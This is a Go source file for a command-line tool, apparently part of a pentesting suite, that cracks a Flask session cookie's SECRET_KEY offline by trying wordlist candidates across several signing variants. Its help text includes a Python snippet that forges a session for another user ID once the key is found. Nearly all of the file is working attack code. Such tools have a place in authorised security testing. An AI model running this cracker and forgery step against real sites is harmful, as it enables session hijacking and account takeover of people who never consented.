package main

import (
	"bufio"
	"crypto/hmac"
	"crypto/sha1"
	"crypto/sha256"
	"encoding/base64"
	"flag"
	"fmt"
	"hash"
	"os"
	"os/signal"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const version = "1.0"

var (
	cookie   = flag.String("c", "", "cookie de sessão Flask completo (payload.ts.sig)")
	wordlist = flag.String("w", "", "wordlist de candidatas a SECRET_KEY (\"-\" = stdin)")
	salt     = flag.String("salt", "cookie-session", "salt do signer (Flask usa 'cookie-session')")
	workers  = flag.Int("c-workers", 0, "goroutines (padrão: nº de CPUs)")
	verify   = flag.String("verify", "", "testa uma única secret e mostra as assinaturas calculadas")
	quiet    = flag.Bool("q", false, "só imprime a secret encontrada")
	_        = func() bool {
		flag.BoolVar(&jsonOut, "json", false, "NDJSON em stdout (ver ../EVENTOS.md)")
		return true
	}()
	allComb = flag.Bool("all", true, "testa todas as combinações derivação×digest (hmac/concat/django × sha1/sha256)")
)

func usage() {
	w := flag.CommandLine.Output()
	fmt.Fprintf(w, `flasksigcrack %s — quebra offline do SECRET_KEY de um cookie de sessão Flask

Reconstrói a assinatura itsdangerous para cada candidata e compara com a do
cookie. Tudo local: zero requisições ao alvo. Com a chave, forje a sessão.

USO
  flasksigcrack -c '<cookie>' -w <wordlist> [opções]

OPÇÕES
`, version)
	flag.PrintDefaults()
	fmt.Fprintf(w, `
SAÍDA
  A secret vai para stdout ("secret: <valor>  [derivacao/digest]"). Saída 0=achou,
  1=esgotou, 2=erro de uso.

EXEMPLOS
  flasksigcrack -c 'eyJ1aWQiOjMzfQ.ambc0A.BqCK...' \
                -w seclists/Passwords/Leaked-Databases/rockyou.txt
  flasksigcrack -c '<cookie>' -verify 'changeme'    # confere uma secret conhecida

FORJAR (depois de achar a secret, em Python):
  from itsdangerous import URLSafeTimedSerializer as S
  from flask.sessions import TaggedJSONSerializer
  s=S('<secret>',salt='cookie-session',serializer=TaggedJSONSerializer(),
      signer_kwargs={'key_derivation':'hmac','digest_method':__import__('hashlib').sha1})
  print(s.dumps({'uid':1}))
`)
}

type variant struct {
	name   string
	deriv  func(secret, salt []byte, h func() hash.Hash) []byte
	digest func() hash.Hash
}

func hmacDerive(secret, salt []byte, h func() hash.Hash) []byte {
	m := hmac.New(h, secret)
	m.Write(salt)
	return m.Sum(nil)
}
func concatDerive(secret, salt []byte, h func() hash.Hash) []byte {
	d := h()
	d.Write(salt)
	d.Write(secret)
	return d.Sum(nil)
}
func djangoDerive(secret, salt []byte, h func() hash.Hash) []byte {
	d := h()
	d.Write(salt)
	d.Write([]byte("signer"))
	d.Write(secret)
	return d.Sum(nil)
}

func buildVariants() []variant {
	digs := map[string]func() hash.Hash{"sha1": sha1.New, "sha256": sha256.New}
	derivs := []struct {
		n string
		f func(secret, salt []byte, h func() hash.Hash) []byte
	}{{"hmac", hmacDerive}, {"django-concat", djangoDerive}, {"concat", concatDerive}}
	var vs []variant
	for _, dn := range []string{"sha1", "sha256"} {
		for _, dv := range derivs {
			vs = append(vs, variant{dv.n + "/" + dn, dv.f, digs[dn]})
		}
	}
	return vs
}

func sign(secret []byte, v variant, saltB, value []byte) string {
	key := v.deriv(secret, saltB, v.digest)
	m := hmac.New(v.digest, key)
	m.Write(value)
	return base64.RawURLEncoding.EncodeToString(m.Sum(nil))
}

func main() {
	flag.Usage = usage
	flag.Parse()
	jsonBegin(os.Args[1:])
	if *cookie == "" {
		jsonEnd(false, "-c (cookie) é obrigatório")
		fmt.Fprintln(os.Stderr, "erro: -c (cookie) é obrigatório")
		usage()
		os.Exit(2)
	}
	parts := strings.Split(*cookie, ".")
	if len(parts) != 3 {
		fmt.Fprintf(os.Stderr, "erro: cookie deve ter 3 partes payload.ts.sig, tem %d\n", len(parts))
		jsonEnd(false, "cookie não tem 3 partes")
		os.Exit(2)
	}
	value := []byte(parts[0] + "." + parts[1])
	want := parts[2]
	saltB := []byte(*salt)
	variants := buildVariants()
	if !*allComb {
		variants = variants[:1]
	}

	if *verify != "" {
		for _, v := range variants {
			got := sign([]byte(*verify), v, saltB, value)
			mark := "não"
			if got == want {
				mark = "CONFERE"
			}
			fmt.Printf("[%-16s] %s  %s\n", v.name, got, mark)
		}
		return
	}
	if *wordlist == "" {
		fmt.Fprintln(os.Stderr, "erro: -w (wordlist) é obrigatório sem -verify")
		jsonEnd(false, "-w é obrigatório sem -verify")
		os.Exit(2)
	}

	n := *workers
	if n <= 0 {
		n = runtime.NumCPU()
	}
	var in *os.File
	var err error
	if *wordlist == "-" {
		in = os.Stdin
	} else if in, err = os.Open(*wordlist); err != nil {
		fmt.Fprintf(os.Stderr, "erro: %v\n", err)
		jsonEnd(false, err.Error())
		os.Exit(2)
	}
	defer in.Close()

	words := make(chan string, 16384)
	var tried int64
	var found atomic.Value
	stop := make(chan struct{})
	var closeOnce sync.Once
	var wg sync.WaitGroup

	for i := 0; i < n; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for w := range words {
				sb := []byte(w)
				for _, v := range variants {
					if sign(sb, v, saltB, value) == want {
						found.Store(w + "\x00" + v.name)
						closeOnce.Do(func() { close(stop) })
						return
					}
				}
				atomic.AddInt64(&tried, 1)
			}
		}()
	}

	go func() {
		t := time.NewTicker(2 * time.Second)
		defer t.Stop()
		st := time.Now()
		for {
			select {
			case <-stop:
				return
			case <-t.C:
				if !*quiet {
					c := atomic.LoadInt64(&tried)
					fmt.Fprintf(os.Stderr, "\r[*] %d candidatas (%.0f/s)   ", c, float64(c)/time.Since(st).Seconds())
				}
			}
		}
	}()

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)
	sc := bufio.NewScanner(in)
	sc.Buffer(make([]byte, 1<<20), 1<<20)
feed:
	for sc.Scan() {
		select {
		case <-stop:
			break feed
		case <-sig:
			closeOnce.Do(func() { close(stop) })
			break feed
		case words <- sc.Text():
		}
	}
	close(words)
	wg.Wait()
	if !*quiet {
		fmt.Fprintf(os.Stderr, "\r%60s\r", "")
	}
	if v := found.Load(); v != nil {
		p := strings.SplitN(v.(string), "\x00", 2)
		emit("cracked", ev{"value": *cookie, "plain": p[0], "type": "flask-" + p[1]})
		emit("finding", ev{"ftype": "flask-segredo-fraco", "sev": "crit",
			"title":  "SECRET_KEY do Flask quebrada: " + p[0],
			"detail": "a assinatura do cookie confere com a secret " + p[0] + " (" + p[1] + "); quem a tem forja qualquer sessão",
			"alvo":   p[0], "valor": p[0]})
		if !jsonOut {
			fmt.Printf("secret: %s  [%s]\n", p[0], p[1])
		}
		jsonEnd(true, "")
		return
	}
	fmt.Fprintf(os.Stderr, "nada encontrado em %d candidatas\n", atomic.LoadInt64(&tried))
	jsonEnd(true, "")
	os.Exit(1)
}
